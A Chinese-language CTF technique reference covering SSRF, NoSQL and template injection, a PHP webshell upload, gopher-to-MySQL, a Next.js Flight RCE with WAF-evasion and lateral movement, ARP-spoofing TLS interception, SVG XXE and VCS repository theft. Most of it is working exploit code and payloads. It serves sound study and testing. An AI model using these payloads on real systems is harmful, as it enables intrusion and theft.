# 服务端高级技术（第 4 部分）

## 目录
- [WeasyPrint SSRF 与文件读取（CVE-2024-28184，Nullcon 2026）](#weasyprint-ssrf--file-read-cve-2024-28184-nullcon-2026)
  - [变体 1：通过附件预言机实现盲 SSRF](#variant-1-blind-ssrf-via-attachment-oracle)
  - [变体 2：通过 file:// 附件读取本地文件](#variant-2-local-file-read-via-file-attachment)
- [MongoDB 正则注入 / $where 盲预言机（Nullcon 2026）](#mongodb-regex-injection--where-blind-oracle-nullcon-2026)
- [通过路径遍历的 Pongo2 / Go 模板注入（Nullcon 2026）](#pongo2--go-template-injection-via-path-traversal-nullcon-2026)
- [通过 ZIP 上传 PHP Webshell（Nullcon 2026）](#zip-upload-with-php-webshell-nullcon-2026)
- [针对隐藏文件的 basename() 绕过（Nullcon 2026）](#basename-bypass-for-hidden-files-nullcon-2026)
- [用于 SSRF 到 SMTP 的 wget CRLF 注入（SECCON 2017）](#wget-crlf-injection-for-ssrf-to-smtp-seccon-2017)
- [Gopher SSRF 到 MySQL 盲注 SQLi（34C3 CTF 2017、AceBear 2018）](#gopher-ssrf-to-mysql-blind-sqli-34c3-ctf-2017-acebear-2018)
- [React Server Components Flight 协议 RCE（Ehax 2026）](#react-server-components-flight-protocol-rce-ehax-2026)
  - [第 1 步 — 通过 HTTP 头识别 RSC](#step-1--identify-rsc-via-http-headers)
  - [第 2 步 — 利用 Flight 反序列化实现 RCE](#step-2--exploit-flight-deserialization-for-rce)
  - [第 3 步 — 通过 NEXT_REDIRECT 回传数据](#step-3--exfiltrate-data-via-next_redirect)
  - [第 4 步 — 绕过 WAF 关键字过滤](#step-4--bypass-waf-keyword-filters)
  - [第 5 步 — RCE 后的枚举](#step-5--post-rce-enumeration)
  - [第 6 步 — 到内部服务的横向移动](#step-6--lateral-movement-to-internal-services)
- [通过 sslsplit + arpspoof 拦截 AMQP/TLS（TAMUctf 2019）](#amqptls-interception-via-sslsplit--arpspoof-tamuctf-2019)
- [通过超大 width= 的 CairoSVG XXE（BSidesSF 2019）](#cairosvg-xxe-via-oversized-width-bsidessf-2019)
- [通过 bzr check 循环重建 Bazaar（.bzr）仓库（STEM CTF 2019）](#bazaar-bzr-repository-reconstruction-via-bzr-check-loop-stem-ctf-2019)

另见：[server-side-advanced.md](server-side-advanced.md) 了解第 1 部分（ExifTool DjVu、Go rune/byte、ZIP 符号链接、路径遍历绕过、Nginx alias、Unicode 同形字、Ruby Regexp.escape、/dev/fd、Flask/Werkzeug 调试、XXE DTD 过滤绕过、%2f 绕过）。另见：[server-side-advanced-2.md](server-side-advanced-2.md) 了解第 2 部分。另见：[server-side-advanced-3.md](server-side-advanced-3.md) 了解第 3 部分。

---

## WeasyPrint SSRF 与文件读取（CVE-2024-28184，Nullcon 2026）

**模式（Web 2 Doc 1/2）：** 应用使用 WeasyPrint 将用户提供的 URL 转换为 PDF。附件获取会绕过内部请求头检查，并能读取本地文件。

### 变体 1：通过附件预言机实现盲 SSRF
WeasyPrint `<a rel="attachment" href="...">` 会在一条独立的代码路径中获取该 URL，不携带 `X-Fetcher` 或类似的内部请求头。如果目标仅限 localhost，附件获取会从 localhost 成功发起。

**布尔预言机：** 仅当目标返回 HTTP 200 时，嵌入文件才会出现在 PDF 中：
```python
# Check for embedded attachment in PDF
def has_attachment(pdf_bytes):
    return b"/Type /EmbeddedFile" in pdf_bytes

# Blind extraction via charCodeAt oracle
for i in range(flag_len):
    for ch in charset:
        html = f'<a rel="attachment" href="http://127.0.0.1:5000/admin/flag?i={i}&c={ch}">A</a>'
        pdf = convert_url_to_pdf(host_html(html))
        if has_attachment(pdf):
            flag += ch; break
```

### 变体 2：通过 file:// 附件读取本地文件
```html
<!-- Host this HTML, submit URL to converter -->
<link rel="attachment" href="file:///flag.txt">
```
**提取：** `pdfdetach -save 1 -o flag.txt output.pdf`

**关键洞察：** WeasyPrint 会处理 `<link rel="attachment">` 和 `<a rel="attachment">` —— 两者都可以引用 `file://` 或内部 URL。附件会作为文件流嵌入到 PDF 中。

---

## MongoDB 正则注入 / $where 盲预言机（Nullcon 2026）

**模式（CVE DB）：** 搜索输入被插入到 MongoDB 查询中的 `/.../i` 正则中。通过跳出正则上下文来注入任意 JS 条件。

**注入 payload：**
```text
a^/)||(<JS_CONDITION>)&&(/a^
```
这会破坏正则上下文并注入一个布尔条件。结果数量会揭示真值。

**二分查找提取：**
```python
def oracle(condition):
    # Inject into regex context
    payload = f"a^/)||(({condition}))&&(/a^"
    html = post_search(payload)
    return parse_result_count(html) > 0

# Find flag length
lo, hi = 1, 256
while lo < hi:
    mid = (lo + hi + 1) // 2
    if oracle(f"this.product.length>{mid}"): lo = mid
    else: hi = mid - 1
length = lo + 1

# Extract each character
for i in range(length):
    l, h = 31, 126
    while l < h:
        m = (l + h + 1) // 2
        if oracle(f"this.product.charCodeAt({i})>{m}"): l = m
        else: h = m - 1
    flag += chr(l + 1)
```

**检测：** MongoDB `$regex` 或 `$where` 中存在未净化的输入。用 `a/)||true&&(/a` 与 `a/)||false&&(/a` 进行测试——不同的结果数量即可确认注入。

---

## 通过路径遍历的 Pongo2 / Go 模板注入（Nullcon 2026）

**模式（WordPress Static Site Generator）：** Go 应用使用 Pongo2 渲染模板。模板参数存在路径遍历，允许渲染上传的文件。

**攻击链：**
1. 上传包含以下内容的文件：`{% include "/flag.txt" %}`
2. 从会话 cookie 获取上传 ID（base64 解码，提取十六进制 ID）
3. 使用遍历请求渲染：`/generate?template=../uploads/<id>/pwn`

**Pongo2 SSTI payload：**
```text
{% include "/etc/passwd" %}
{% include "/flag.txt" %}
{{ "test" | upper }}
```

**检测：** 具备模板渲染 + 文件上传的 Go Web 应用。在源码中检查 `pongo2`、`jet` 或标准 `html/template`。

---

## 通过 ZIP 上传 PHP Webshell（Nullcon 2026）

**模式（virus_analyzer）：** 应用接受 ZIP 上传，解压到 Web 可访问目录，并提供解压后文件的服务。

**利用：**
```bash
# Create PHP webshell
echo '<?php echo file_get_contents("/flag.txt"); ?>' > shell.php
zip payload.zip shell.php
curl -F 'zipfile=@payload.zip' http://target/
# Access: http://target/uploads/<id>/shell.php
```

**变体：**
- 如果 `system()` 被禁用（“Cannot fork”），使用 `file_get_contents()` 或 `readfile()`
- 如果 `.php` 被禁用，尝试 `.phtml`、`.php5`、`.phar`，或先上传 `.htaccess`
- 竞态条件：文件可能在解压后被删除——立即访问

---

## 针对隐藏文件的 basename() 绕过（Nullcon 2026）

**模式（Flowt Theory 2）：** 应用使用 `basename()` 在文件查看器中防止路径遍历，但它只会剥离目录组件。同一目录下的隐藏/点文件仍可访问。

**利用：**
```bash
# basename() allows .lock, .htaccess, etc.
curl "http://target/?view_receipt=.lock"
# .lock reveals secret filename
curl "http://target/?view_receipt=secret_XXXXXXXX"
```

**关键洞察：** `basename()` 不是安全函数——它只提取文件名组件。它不会过滤隐藏文件（`.foo`）、备份文件（`file~`）或任何不含目录分隔符的文件名。

---

## 用于 SSRF 到 SMTP 的 wget CRLF 注入（SECCON 2017）

**模式：** 1.17.1 之前的 wget 版本（尤其是 1.14，常见于 CentOS 7）不会净化 HTTP Host 头中的 CRLF 字符（`%0d%0a`）。当 SSRF 允许控制 wget 获取的 URL 时，向主机名注入 CRLF 可以注入任意协议命令。针对端口 25 上的内部 SMTP 服务器可发送任意邮件。

```text
# CRLF-injected URL targeting internal SMTP on port 25:
# Key: the port :25/ must come at the END to avoid "Bad port number" errors
http://127.0.0.1%0D%0AHELO%20x%0D%0AMAIL%20FROM%3A%3Cattacker%40x.com%3E%0D%0ARCPT%20TO%3A%3Croot%3E%0D%0ADATA%0D%0ASubject%3A%20give%20me%20flag%0D%0Aabc%0D%0A.%0D%0A:25/
```

```python
import requests
import urllib.parse

# Build the CRLF-injected SMTP conversation
smtp_commands = "\r\n".join([
    "HELO x",
    "MAIL FROM:<attacker@x.com>",
    "RCPT TO:<root>",
    "DATA",
    "Subject: give me flag",
    "",
    "Send me the flag please",
    ".",
])

# URL-encode the SMTP commands for injection into the hostname
encoded = urllib.parse.quote(smtp_commands, safe='')

# Port must be at the end to avoid wget "Bad port number" error
ssrf_url = f"http://127.0.0.1{encoded}:25/"

# Trigger the SSRF
requests.post("http://target/fetch", data={"url": ssrf_url})
# wget connects to 127.0.0.1:25 and sends the SMTP commands as part of the HTTP request
# The SMTP server processes the injected commands and delivers the email
```

**关键洞察：** 1.17.1 之前的 wget 不会净化 Host 头中的 CRLF。当 SSRF 能到达内部 SMTP 服务时，CRLF 注入可以发送任意邮件。将端口放在注入字符串的末尾，以避免“Bad port number”错误。这项技术可扩展到任何可通过 SSRF 访问的基于行的协议（FTP、Redis、memcached）。其他 SSRF 技术另见 [server-side.md](server-side.md#ssrf)。

---

## Gopher SSRF 到 MySQL 盲注 SQLi（34C3 CTF 2017、AceBear 2018）

**模式：** 当 SSRF 允许 `gopher://` 协议时，构造原始 MySQL 协议包与使用免密码认证的本地 MySQL 实例通信（CTF 环境常见）。结合基于时间的盲注 SQLi，通过 `SLEEP()` 提取数据。

```python
import urllib.parse
import requests
import time

# Step 1: Capture a real MySQL session with tcpdump
# tcpdump -i lo port 3306 -w mysql.pcap
# Connect to MySQL normally: mysql -u root
# Execute a simple query, then disconnect
# Extract the client auth packet and query packet bytes from the pcap

# Step 2: Build the gopher payload
# MySQL auth packet (handshake response) - extract from pcap
auth_packet = bytearray([
    0x48, 0x00, 0x00, 0x01,  # packet length + sequence
    0x85, 0xa6, 0x03, 0x00,  # client capabilities
    # ... remaining auth packet bytes from tcpdump capture
])

# MySQL query packet
def build_query_packet(sql):
    payload = b'\x03' + sql.encode()  # 0x03 = COM_QUERY
    length = len(payload)
    # MySQL packet: 3-byte length (little-endian) + 1-byte sequence number
    header = length.to_bytes(3, 'little') + b'\x00'
    return header + payload

# Step 3: Time-based blind extraction
flag = ""
for pos in range(1, 50):
    for char in "abcdefghijklmnopqrstuvwxyz0123456789_{}-":
        query = f"SELECT IF(SUBSTRING((SELECT flag FROM secrets LIMIT 1),{pos},1)='{char}',SLEEP(3),0)"
        query_packet = build_query_packet(query)

        # Combine auth + query, URL-encode for gopher
        raw_data = bytes(auth_packet) + bytes(query_packet)
        encoded = urllib.parse.quote(raw_data, safe='')

        # Double-encode if the SSRF handler URL-decodes once
        double_encoded = urllib.parse.quote(encoded, safe='')

        gopher_url = f"gopher://127.0.0.1:3306/_{double_encoded}"

        start = time.time()
        requests.get("http://target/fetch", params={"url": gopher_url})
        elapsed = time.time() - start

        if elapsed > 3.0:
            flag += char
            print(f"Flag so far: {flag}")
            break

print(f"Final flag: {flag}")
```

**关键洞察：** `gopher://` 发送原始 TCP 数据，可与任何 TCP 服务通信。使用 `tcpdump` 捕获一次合法的 MySQL 会话，然后通过 gopher 重放认证 + 查询字节。使用免密码的 MySQL 账号（CTF 环境中常见）。当 SSRF 处理器会做一次 URL 解码时，对 payload 进行双重 URL 编码。该技术同样适用于 PostgreSQL、Redis 以及可从 SSRF 上下文访问的其他 TCP 服务。SQL 注入技术另见 [sql-injection.md](sql-injection.md)。

---

## React Server Components Flight 协议 RCE（Ehax 2026）

**模式（Flight Risk）：** 使用 React Server Components（RSC）的 Next.js 应用。Flight 协议会在服务器上反序列化客户端发送的对象。精心构造的伪造 Flight chunk 可利用构造器链（`constructor → constructor → Function`）实现任意代码执行（CVE-2025-55182）。

### 第 1 步 — 通过 HTTP 头识别 RSC

在 Network 标签中拦截表单提交。RSC 特有的请求头：
```http
POST / HTTP/1.1
Next-Action: 7fc5b26191e27c53f8a74e83e3ab54f48edd0dbd
Accept: text/x-component
Next-Router-State-Tree: %5B%22%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%5D%7D%5D
Content-Type: multipart/form-data; boundary=----x
```

在客户端 JS bundle 中确认服务器函数名：
```javascript
createServerReference("7fc5b26191e27c53f8a74e83e3ab54f48edd0dbd", callServer, void 0, findSourceMapURL, "greetUser")
```

### 第 2 步 — 利用 Flight 反序列化实现 RCE

在 multipart 表单体中构造伪造的 Flight chunk。`_prefix` 字段包含 payload。构造器链（`constructor → constructor → Function`）可在服务器上实现任意 JavaScript 执行。

请求结构：
```http
POST / HTTP/1.1
Host: target
Next-Action: <action_hash>
Accept: text/x-component
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="0"

THE FAKE FLIGHT CHUNK HERE
------x
Content-Disposition: form-data; name="1"

"$@0"
------x--
```

### 第 3 步 — 通过 NEXT_REDIRECT 回传数据

Next.js 内部使用 `NEXT_REDIRECT` 错误进行导航。滥用它通过 `x-action-redirect` 响应头回传数据：

```javascript
throw Object.assign(new Error('NEXT_REDIRECT'), {
  digest: `NEXT_REDIRECT;push;/login?a=${encodeURIComponent(RESULT)};307;`
});
```

服务器响应：
```http
HTTP/1.1 303 See Other
x-action-redirect: /login?a=<exfiltrated_data>;push
```

示例——用 `process.pid` 确认 RCE：
```javascript
throw Object.assign(new Error('NEXT_REDIRECT'), {
  digest: `NEXT_REDIRECT;push;/login?a=${process.pid};307;`
});
// Response: x-action-redirect: /login?a=1;push
```

### 第 4 步 — 绕过 WAF 关键字过滤

当 `child_process`、`execSync`、`mainModule` 等关键字被拦截时（返回带有“WAF Alert”的 403 响应）：

1. **字符串拼接：**
   ```javascript
   p['main'+'Module']['requ'+'ire']('chi'+'ld_pro'+'cess')
   ```

2. **十六进制编码：**
   ```javascript
   '\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63\x65\x73\x73'  // child_process
   '\x65\x78\x65\x63\x53\x79\x6e\x63'                        // execSync
   ```

3. **在 payload 中组合：**
   ```javascript
   var p=process;
   var m=p['main'+'Module'];
   var r=m['requ'+'ire'];
   var c=r('\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63\x65\x73\x73');
   var o=c['\x65\x78\x65\x63\x53\x79\x6e\x63']('id').toString();
   throw Object.assign(new Error('NEXT_REDIRECT'),
     {digest:`NEXT_REDIRECT;push;/login?a=${encodeURIComponent(o)};307;`});
   ```

### 第 5 步 — RCE 后的枚举

```javascript
// Working directory
process.cwd()                        // → /app

// Process arguments
process.argv                         // → /usr/local/bin/node,/app/server.js

// List files
process.mainModule.require('fs').readdirSync(process.cwd()).join(',')

// Read files
process.mainModule.require('fs').readFileSync('vault.hint').toString('hex')

// Check available modules
Object.keys(process.mainModule.require('http'))
```

### 第 6 步 — 到内部服务的横向移动

在发现内部服务后（例如从提示文件中）：
```javascript
// Use nc to reach internal HTTP services
var p=process;var m=p['main'+'Module'];var r=m['requ'+'ire'];
var c=r('\x63\x68\x69\x6c\x64\x5f\x70\x72\x6f\x63\x65\x73\x73');
var o=c['\x65\x78\x65\x63\x53\x79\x6e\x63'](
  'printf "GET /flag.txt HTTP/1.1\\r\\nHost: internal-vault\\r\\n\\r\\n" | nc internal-vault 9009'
).toString();
throw Object.assign(new Error('NEXT_REDIRECT'),
  {digest:`NEXT_REDIRECT;push;/login?a=${encodeURIComponent(o)};307;`});
```

**关键洞察：** NEXT_REDIRECT 机制通过 `x-action-redirect` 响应头提供了可靠的带外数据回传通道。结合通过字符串拼接与十六进制编码绕过 WAF，即使在有过滤的环境中也能实现完整 RCE。

**完整利用链：** 识别 RSC 头 → 构造伪造 Flight chunk → 绕过 WAF → 实现 RCE → 枚举文件系统 → 发现内部服务 → 通过 `nc` 横向移动以获取 flag。

**检测：** 请求中的 `Accept: text/x-component` + `Next-Action` 请求头，客户端 JS 中的 `createServerReference()`，以及表单数据受用户控制的 Next.js Server Actions。

---

## 通过 sslsplit + arpspoof 拦截 AMQP/TLS（TAMUctf 2019）

**模式：** 一个 Web shim 将 JSON 任务 `{"user": "alice", "code": "..."}` 发到内部 RabbitMQ broker 的 `5671/tcp`（AMQPS）上。客户端几乎从不做证书固定，因此将两个主机都 ARP 欺骗到攻击者、并用 sslsplit 终止 TLS，就能得到可记录和改写的明文 AMQP 帧（在流中把 `"alice"` 换成 `"root"` 以提升权限）。

```bash
# 1. Sit between the web server and the broker (both ways)
arpspoof -i eth0 -t 172.30.0.2 172.30.0.4 &
arpspoof -i eth0 -t 172.30.0.4 172.30.0.2 &

# 2. Redirect the AMQP port into sslsplit
sudo iptables -t nat -A PREROUTING -p tcp --destination-port 5671 -j REDIRECT --to-ports 1234
openssl genrsa -out ca.key 4096
openssl req -new -x509 -days 1826 -key ca.key -out ca.crt
mkdir /tmp/sslsplit logdir
sudo sslsplit -D -l connections.log -j /tmp/sslsplit -S logdir/ -k ca.key -c ca.crt ssl 0.0.0.0 1234
cat logdir/*    # shows plaintext AMQP frames with the JSON body

# 3. For on-the-fly rewriting, patch mitmproxy's raw TCP layer:
#    mitmproxy/proxy/protocol/rawtcp.py, RawTCPLayer._handle_server_message():
#        x = buf[:size].tobytes().replace(b'"user": "alice",', b'"user": "root", ')
#        tcp_message = tcp.TCPMessage(dst == server, x)
mitmproxy --mode transparent --listen-port 1234 --ssl-insecure \
          --tcp-hosts 172.30.0.2 --tcp-hosts 172.30.0.4
```

**关键洞察：** 没有证书固定的客户端会接受任何由 CA 签名的证书；sslsplit 终止 TLS 并将明文转发到其日志，因此任何 TLS 包装的协议（AMQP、IRC、MQTT、LDAPS、自定义二进制）都变得可观察，并且——配合一个简单的 mitmproxy 补丁——可被修改。Burp 和 mitmproxy 专注于 HTTPS；对于任意协议，应使用 sslsplit/sslsniff 加上 TCP 层的针孔。

**参考：** TAMUctf 2019 — Homework Help，writeup 13477

---

## 通过超大 width= 的 CairoSVG XXE（BSidesSF 2019）

**模式：** 一个 Web 服务使用 CairoSVG 将用户提供的 SVG 渲染为 PNG。CairoSVG（以及 librsvg/ImageMagick/rsvg-convert）会在光栅化之前解析 XML `DOCTYPE` 实体，因此引用在 `<text>` 内的 XXE 实体会被绘制到 PNG 中。关键在于：渲染出的像素必须能容纳该字符串——对于 `/proc/self/status` 这类大文件，需把 `width` 调高到约 20000（最大约 34000，再高服务器会在光栅化期间超时），这样文本才不会被裁剪。

```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg [<!ENTITY xx SYSTEM "file:///proc/self/status">]>
<svg height="300" width="20000" xmlns="http://www.w3.org/2000/svg">
  <text x="0" y="15" fill="red">test &xx;; test</text>
</svg>
```

上传、下载该 PNG，从图像中读出 flag（肉眼或 OCR）。在寻找 flag 路径时，先转储 `/proc/self/status` 找到 PID，然后探测 `/proc/<pid>/cwd/flag.txt`、`/proc/<pid>/cmdline` 和 `/proc/<pid>/environ`。如果第一遍被裁剪（例如 width=3000），用更大的宽度重新渲染——BSidesSF 2019 SVGMagic 中 flag 仅在 `width="3000"` 时出现，因为目标路径很短。

**关键洞察：** 尊重 DOCTYPE + ENTITY 展开的 SVG 渲染器与任何 XML 解析器一样存在 XXE 漏洞；增大 `width` 以容纳大文件内容，并记住输出通道是*像素*而非文本——对 PNG 做 OCR 后再 `grep` flag（例如 `tesseract img.png -`），或手动打开查看。

**参考：** BSidesSF 2019 CTF — SVGMagic (PNGSVG)，writeup 13711。另见 [server-side-2.md](server-side-2.md) 中的 svglib 变体。

---

## 通过 bzr check 循环重建 Bazaar（.bzr）仓库（STEM CTF 2019）

**模式：** Web 服务器暴露了 `/.bzr/`（索引返回 HTTP 403，文件返回 200）。Bazaar 将历史存储为少量索引 + pack 文件；`bzr check` 能容忍不完整的仓库，并在数据缺失时在错误消息中给出期望的路径。一个读取每个错误并 `wget` 相应文件的循环即可重建仓库，之后 `bzr revert` 和 `bzr diff` 就能暴露每一个已提交的版本——包括后来被移除的机密。

```bash
# 1. Seed a local repo so bzr has a skeleton to work with
mkdir ctf && cd ctf && bzr init
echo foo > foo.txt && bzr add && bzr commit -m init && rm foo.txt

# 2. Replace the pointer files with copies from the victim
cd .bzr/branch     && rm last-revision && wget http://target/.bzr/branch/last-revision
cd ../checkout     && rm dirstate       && wget http://target/.bzr/checkout/dirstate
cd ../repository   && rm pack-names     && wget http://target/.bzr/repository/pack-names
cd ../../

# 3. Loop until bzr check stops complaining about missing indices/packs
while true; do
  OUT=$(bzr check 2>&1)
  [[ "$OUT" != *"No such file:"* ]] && break
  F=$(echo "$OUT" | sed 's/.*\([0-9a-f]\{32\}\).*/\1/')
  for EXT in cix iix rix six tix; do
    wget -P .bzr/repository/indices/ "http://target/.bzr/repository/indices/$F.$EXT"
  done
  wget -P .bzr/repository/packs/ "http://target/.bzr/repository/packs/$F.pack"
done
bzr revert

# 4. Mine every revision for interesting diffs
for R in $(bzr log --line | awk '{print $1}'); do bzr diff -r$((R-1))..$R; done
```

**关键洞察：** 暴露的 `.bzr/`（或 `.git/`、`.hg/`、`.svn/`）目录会泄露完整的提交历史；bzr 尤其友好，因为它能容忍不完整的仓库并逐字报告缺失的路径，因此一个循环 wget 的解法就能完成工作。始终对所有版本做 diff，而不仅仅是 `HEAD`——flag、钱包密钥和解密密钥常常在后续提交中被*移除*，但仍可恢复。树重建完成后，还可以串联 STEM CTF “Medium is overrated” 这类挑战，其中版本 N 存储 base64 密文，版本 M 存储 AES-ECB 密钥。

**参考：** STEM CTF Cyber Challenge 2019 — My First Blog & Medium is overrated，writeup 13380 和 13379
